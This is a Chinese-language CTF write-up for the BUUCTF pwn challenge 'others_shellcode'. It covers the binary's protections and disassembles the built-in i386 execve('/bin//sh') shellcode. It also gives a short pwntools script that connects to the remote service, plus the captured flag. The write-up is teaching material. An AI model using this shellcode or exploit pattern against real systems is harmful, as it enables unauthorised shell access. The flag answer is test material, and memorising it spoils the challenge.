---
title: others_shellcode 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2shellcode
categories:
  - - CTF题解
    - Pwn
date: 2026-12-06 21:23:44
---


# others_shellcode 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | BUUCTF（others_shellcode） |
| Arch | `i386-32-little` |
| RELRO | `Partial RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `PIE enabled` |
| Stripped | `No` |
| 远端 | `30496d3bed81d7222b7f0865.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 第一件事就是 `call getShell`，跟过去看：

```asm
push edx            ; NULL
push 0x68732f2f     ; "//sh"
push 0x6e69622f     ; "/bin"
mov ebx, esp        ; ebx = "/bin//sh"
push edx
push ebx
mov ecx, esp        ; argv
mov eax, 0xb        ; execve
int 0x80
```

现成的 `execve("/bin//sh", NULL, NULL)`，一个字节都不用补。

## 0x02 利用

连上去就是 shell，直接读 flag 就行

```bash
cat /flag
```

## 0x03 EXP

```python
from pwn import *

context(arch='i386', os='linux', log_level='debug')
host = "30496d3bed81d7222b7f0865.tcp-ctf2.dasctf.com"
io = remote(host, 9999, ssl=True, sni=host)
io.interactive()
```

## 0x04 Flag

```
CTF2{6c71ac3e-a4f1-437e-a2e7-6c0be07dd0bd}
```
